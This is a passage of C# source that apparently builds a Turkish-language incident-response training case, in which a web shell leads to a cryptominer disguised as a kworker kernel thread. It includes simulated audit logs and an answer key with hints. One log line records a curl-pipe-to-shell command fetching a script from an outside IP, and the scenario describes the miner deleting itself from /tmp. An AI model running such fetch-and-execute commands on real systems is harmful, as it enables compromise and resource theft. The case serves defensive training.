        b.Event(42, "audit", "type=EXECVE uid=33 (www-data) ppid=802 comm=\"sh\" a0=\"sh\" a1=\"-c\" a2=\"curl -s http://185.199.110.42/k.sh | sh\"", 6612, "execve-curl");
        b.Event(43, "audit", "type=EXECVE uid=33 (www-data) ppid=6612 exe=\"/tmp/.X11-unix/.k/kworker\" argv0=\"kworker/u8:2\"", 6620, "execve-miner");
        b.Event(43, "audit", "type=UNLINK uid=33 name=\"/tmp/.X11-unix/.k/kworker\"", 6620, "unlink");
        b.Event(44, "netfilter", "OUT SRC=10.0.4.12 DST=185.199.110.42 PROTO=TCP DPT=3333 SYN", 6620, "net-3333");
        b.Event(60, "izleme", "uyarı: CPU kullanımı %95 (15 dk ortalama), yanıt süresi p95 2,4 s", null, "monitor-cpu");
        b.Event(80, "video-ekibi", "not: gece dönüştürme işleri normalden yavaş bitiyor", null, "video-note");

        var tel = b.Build(memTotal: 8192, baseUsed: 2300, hiddenProcs: 92);
        return new CaseFile
        {
            Id = "misafir", Code = "SD-2026-0438", Title = "Sessiz Misafir",
            Host = "shop-web-02", Os = "Debian 12 · çekirdek 6.1 · 4 çekirdek · 8 GB",
            Brief = "Gece boyunca e-ticaret sitesinin yanıt süreleri üç katına çıktı ve CPU %95'te sabitlendi. Video ekibi, gece çalışan ffmpeg dönüştürme işlerini " +
                    "suçluyor; operasyon ekibi ise bir çekirdek iş parçacığının (kworker) takıldığını düşünüyor. Gerçekte ne olduğunu ortaya çıkarın.",
            ReportedBy = "Operasyon ekibi",
            Symptoms = new[] { "01:13'ten itibaren CPU %95+", "p95 yanıt süresi 0,8 s → 2,4 s", "ps çıktısında yüksek CPU'lu bir kworker" },
            Difficulty = "Zor",
            Clock0 = Night, Samples = CaseBuilder.Samples, IncidentAt = 60,
            Processes = tel.Processes, Events = tel.Events, MemTotalMb = 8192, Cores = 4,
            MemFree = tel.MemFree, Load = tel.Load, ProcCount = tel.ProcCount,
            Solution = new CaseSolution(
                6620, new[] { 802, 6612 }, Mechanism.Masquerade,
                W(("lineage:6620", 0.25), ("attrs:6620", 0.25), ("sustained:6620:cpu", 0.2), ("event:execve-miner", 0.15), ("event:execve-curl", 0.15)),
                T(("lineage:6620", "Gerçek çekirdek iş parçacıklarının ebeveyni kthreadd'dir (pid 2). 'kworker/u8:2' ise init'in altında ve bir dosyadan çalışıyor: kılık değiştirmiş."),
                  ("attrs:6620", "Çalıştırılabilir dosya /tmp altında ve silinmiş, sahibi www-data, 3333 numaralı porta (madencilik havuzu) bağlı."),
                  ("sustained:6620:cpu", "01:13'ten beri kesintisiz ~%370 CPU, yani 4 çekirdeğin neredeyse tamamı. Periyodik değil, sürekli."),
                  ("event:execve-miner", "Denetim kaydı: www-data, /tmp'deki dosyayı 'kworker/u8:2' adıyla çalıştırdı."),
                  ("event:execve-curl", "Giriş noktası: php-fpm işçisi (802) uzak bir betiği indirip kabukta çalıştırdı.")),
                ffmpegPids.SelectMany(p => new[]
                {
                    ($"zscore:{p}:cpu", "ffmpeg sıçramaları 15 dakikalık periyotla tekrarlanan zamanlanmış iştir; sabit yükü açıklamaz."),
                    ($"sustained:{p}:cpu", "Her ffmpeg çalıştırması 6 dakika sürüyor; CPU ise aralıksız dolu."),
                    ($"changepoint:{p}:cpu", "ffmpeg'in kısa yaşamında anlamlı bir değişim noktası yok."),
                }).Concat(new[] { ("lineage:47", "kworker/u8:0 gerçek bir çekirdek iş parçacığı: ebeveyni kthreadd.") })
                  .ToDictionary(x => x.Item1, x => x.Item2),
                "01:11'de yüklenen thumb.php web kabuğu, php-fpm işçisi 802 üzerinden uzak bir betik çalıştırdı. Betik /tmp'ye bir kripto madenci bıraktı, onu " +
                "'kworker/u8:2' adıyla başlattı ve diskten sildi. Kabuk hemen çıktığı için madenci yetim kaldı ve init'e devredildi; bu da onu çekirdek iş parçacıkları " +
                "arasında doğal görünmekten çıkaran ayrıntı oldu. Madenci 4 çekirdeğin ~%92'sini sürekli kullanarak siteyi yavaşlattı. ffmpeg işleri gerçek ama periyodik ve kısa."),
        };
    }
}
